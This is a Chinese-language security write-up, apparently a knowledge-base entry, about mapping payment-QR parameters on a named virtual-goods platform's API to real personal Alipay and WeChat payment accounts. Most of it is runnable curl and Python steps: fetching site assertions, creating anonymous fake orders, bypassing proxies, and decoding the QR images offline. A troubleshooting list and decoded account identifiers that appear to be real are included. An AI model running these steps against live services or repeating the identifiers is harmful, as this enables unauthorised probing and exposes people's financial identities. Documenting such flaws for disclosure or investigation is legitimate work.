# 收款码 v 指纹 → 真实个人收款账号的确定性映射（agent 型白标站匿名建单即下发）

## 一句话结论
`/api/content/pay-qr?channel=<ch>&v=<64hex>` 里的 `v` 不是随机会话号，而是**收款账户的确定性键**：同一个 `v` 永远返回同一张静态个人收款码（响应 `ETag` 直接等于 `v`，`cache-control: immutable, max-age=604800`），离线解码即得真实个人支付宝/微信收款账号。任何拿到过订单响应、CDN/代理日志或缓存副本的人，都能在**不访问目标、无任何凭据**的情况下把 `v` 还原成收款人账号。agent 型白标站（`responsibilities.payment=inherit_platform`）匿名建单同样下发平台的码池，因此该映射是**平台级**的，不随 agent 隔离。

## 前置条件
- 目标为多品牌代充/虚拟商品平台，统一后端在 `api.<平台域>`，前端品牌站与 agent 白标站靠 `X-Site-Host` 路由
- 零账号 / 零 Cookie / 零 Authorization / 零 Token 即可建单与取码
- 需要 `python3 + opencv-python`（或任意二维码解码库）做离线解码；解码过程**完全离线**，不再产生任何请求
- **必须 `curl -sk --noproxy '*'` 直连**：走平台 mitm/记录型代理会改写或不录制；品牌前端域不提供该图片（返回 SPA 404 HTML），只有 api 域能取

## Step 1 · 确认 agent 型白标站的支付归属（1 发）
```bash
API='https://api.ailighthousehub.com'; SITE='<agent型白标站域名>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -H "X-Site-Host: $SITE" -H "Origin: https://$SITE" \
  "$API/api/content/site?host=$SITE" -o site.json -w 'http=%{http_code} size=%{size_download}\n'
python3 - <<'PY'
import json; d=json.load(open('site.json'))['data']; c=d.get('content') or {}
print('assertion_len', len(d.get('siteAssertion') or ''))
print(json.dumps(c.get('agentSite',{}).get('responsibilities',{}).get('payment'),ensure_ascii=False))
print(json.dumps({k:c.get('agentSite',{}).get(k) for k in ('id','agentId','handle','operatingMode')},ensure_ascii=False))
open('assertion.txt','w').write(d.get('siteAssertion') or '')
PY
```
判据：`agentSite.operatingMode=hybrid` 且 `responsibilities.payment = {"source":"inherit_platform","subject":"platform","enabled":true}` ⇒ 该白标站的收款由平台承担，建单会拿到**平台**码池。

## Step 2 · 匿名建单拿 v（2 发，含一次负控）
```bash
A=$(cat assertion.txt)
mk(){ python3 -c "
import json,sys,uuid
b={'email':'probe@example.com','password':'<任意6位>','quantity':1,'device':'pc','locale':'zh-CN',
   'idempotencyKey':str(uuid.uuid4())}
if sys.argv[1]=='list':
    b.update({'sku':'<列表内SKU>','listingId':'<LIST-xxxxxx>','source':'<站点>/LIST-xxxxxx'})
else:
    b.update({'sku':'SKU-CUSTOM','customAmount':'109','customNote':'qr-map-probe',
              'source':'<站点>/CUSTOM-PAY'})
print(json.dumps(b,ensure_ascii=False))" "$1"; }

# 负控：用 agent 站商品列表里的 listingId 下单 → 本实例 400/86B {"success":false,"error":{"code":"INVALID_INPUT","message":"商品 SKU 不合法。"}}
# 正路：SKU-CUSTOM + customAmount（列表外自定义金额）→ 201
mk custom > body.json
curl -sk --noproxy '*' -X POST --max-time 40 -A "$UA" \
  -H 'Content-Type: application/json' -H "X-Site-Host: $SITE" -H "X-Site-Brand: agent" \
  -H "X-Site-Assertion: $A" -H "Origin: https://$SITE" --data-binary @body.json \
  "$API/api/orders" -o order.json -w 'http=%{http_code} size=%{size_download}\n'
```
本实例实测 `201 / 254218B`（响应内联两张 base64 二维码，故体积大）。取字段：
```
data.order.orderNo           YLJ2611121553054116
data.order.lookupToken       f5465af998d2
data.order.status            pending_payment
data.order.paymentPlan       {"subject":"platform","provider":"personal_code","configVersion":2,"amount":"¥108.57"}
data.order.paymentCodeId     code-1780595053351-824317
data.order.paymentCodeImage  https://api.../api/content/pay-qr?channel=alipay_personal&v=4c677eb1e303376bc178caf856048ce2b4f116df169d028c56e16649b67a0e31
data.order.paymentOptions[1] wechat_personal & v=cc53575e3685176ea065db0995d547fcd487459438ab76bf0a673a2826c138ed
```
`paymentPlan.subject=platform` 是 agent 站的关键判据：订单由平台侧收款，码不属于 agent。

## Step 3 · 验证 v 是确定性键（3 发）
```bash
V=4c677eb1e303376bc178caf856048ce2b4f116df169d028c56e16649b67a0e31
curl -sk --noproxy '*' -D hdr.txt -o a.jpg -w 'with_v http=%{http_code} size=%{size_download} type=%{content_type}\n' \
  "$API/api/content/pay-qr?channel=alipay_personal&v=$V"
sha256sum a.jpg
grep -iE '^(etag|cache-control|content-type)' hdr.txt
curl -sk --noproxy '*' -o n.bin -w 'no_v http=%{http_code} size=%{size_download}\n' "$API/api/content/pay-qr?channel=alipay_personal"
```
本实例实测：
| 观测 | 值 |
|---|---|
| with_v | `200 / 45303B / image/jpeg`，sha256 `bd33245de1ad93b0e6ceea66aa5116ba95836eee9c6d6ae10f44ff6276736e17` |
| 响应头 | `etag: "4c677eb1e303376bc178caf856048ce2b4f116df169d028c56e16649b67a0e31"`（**逐字等于 v**）、`cache-control: public, max-age=604800, immutable` |
| 跨时段复取（10+ 分钟后） | 同 v 同 sha256，字节级一致 ⇒ 非随机出图 |
| 缺 v / 伪造 64hex v | `404 / 0B` |
| 品牌前端域同名路径 | `404 / 140362B / text/html`（SPA 兜底页，非图片） |

**ETag == v** 是本条的核心指纹：说明服务端把 v 直接当作图片内容键，v→图片是纯映射表，没有任何每次请求生成的随机因子。

## Step 4 · 离线解码补全映射（0 请求）
```python
import cv2, hashlib
for f in ('a.jpg','b.jpg'):
    img = cv2.imread(f)
    payload, pts, _ = cv2.QRCodeDetector().detectAndDecode(img)
    print(f, img.shape, hashlib.sha256(open(f,'rb').read()).hexdigest(), payload)
```
本实例实测（仅一条无害的 `ECI is not supported properly` 警告）：
```
a.jpg (415,416,3) bd33245de1ad93b0e6ceea66aa5116ba95836eee9c6d6ae10f44ff6276736e17
      -> https://qr.alipay.com/tsx11783ztd29ichyquni97
b.jpg (416,414,3) 89c98bb072ca23256d5ede02878aaff11df03c66e444057a7036e41a75d5136b
      -> wxp://f2f0mnrpJ0lRSfYRcmxLzkgZmRgybw7Mi94p0VgKHr3JeJQ
```
载荷特征：**只有收款账户标识，不含金额、订单号、商户号、时间戳**。`https://qr.alipay.com/<id>` 与 `wxp://<id>` 都是个人收款码形态（扫码后由付款人手填金额），可直接在对应 App 内验证收款人昵称/实名尾字。

## 判据速查
| 观测 | 结论 |
|---|---|
| `ETag` 逐字等于 `v`，且跨时段同 v 同 sha256 | v 是收款账户的确定性键（本条命中核心） |
| 二维码载荷 `https://qr.alipay.com/<id>` / `wxp://<id>`，无金额/订单/商户 | 静态个人码 ⇒ 直接指向真实个人收款账号 |
| `paymentPlan.subject=platform` + agent 站 `responsibilities.payment=inherit_platform` | agent 白标站用平台码池，映射是平台级、跨白标站通用 |
| 缺 v / 伪造 v → 404/0B；品牌前端域 → SPA 404 HTML | 只 api 域提供；报「前端打不开」不是阴性 |

## 常见失败原因
1. **用列表内 listingId 下单**：agent 站商品列表里的 `LIST-xxxxxx` 未必在本站可售，本实例回 `400/86B INVALID_INPUT 商品 SKU 不合法`。改用 `SKU-CUSTOM` + `customAmount` 必成。
2. **忘了 `X-Site-Assertion`**：`/api/orders` 需要它（从 Step 1 的 `/api/content/site?host=` 现取，勿写死；短时效）。
3. **打品牌前端域**：`<SITE>/api/content/pay-qr` 返回 SPA 404 HTML（14 万字节），不是图片，容易被误判为「接口下线」。
4. **走代理**：TLS EOF / 响应被改写 → 全阴性；必须 `--noproxy '*'`。
5. **`v` 未 URL 原样传**：64hex 无需转义，但不要截断（截断必 404）。
6. **解码库**：openCV 对 JPEG 里的 ECI 段会打警告但仍能解；若失败换 `pyzbar`。

## 影响与边界
- 泄露面：`v` → 真实个人支付宝/微信收款账号的**可离线、可批量化**映射。一次订单响应、一条 nginx access log、一份 CDN 缓存（`immutable, max-age=604800`）即足以在事后还原收款人账号，无需再触达目标。
- `v` 池很小且跨订单、跨品牌复用（另见 kb#27876），因此少量 v 即可覆盖大片订单与多个白标站；同一批数据可反推收款组织规模与归属。
- 不构成认证绕过、不改订单状态、不产生资金操作；属隐私/身份信息泄露（收款人真实账号暴露给任意匿名下单者）。
- 与 kb#27876（channel 不参与选图、静态码无金额致对账缺口）互补：那条讲**渠道绑定/对账口径**，本条讲**v 作为身份键的离线反查能力 + agent 白标站继承平台码池**；与 kb#28135（兑换码 codeImage 解码出同一支付宝账号）互为不同入口的交叉印证。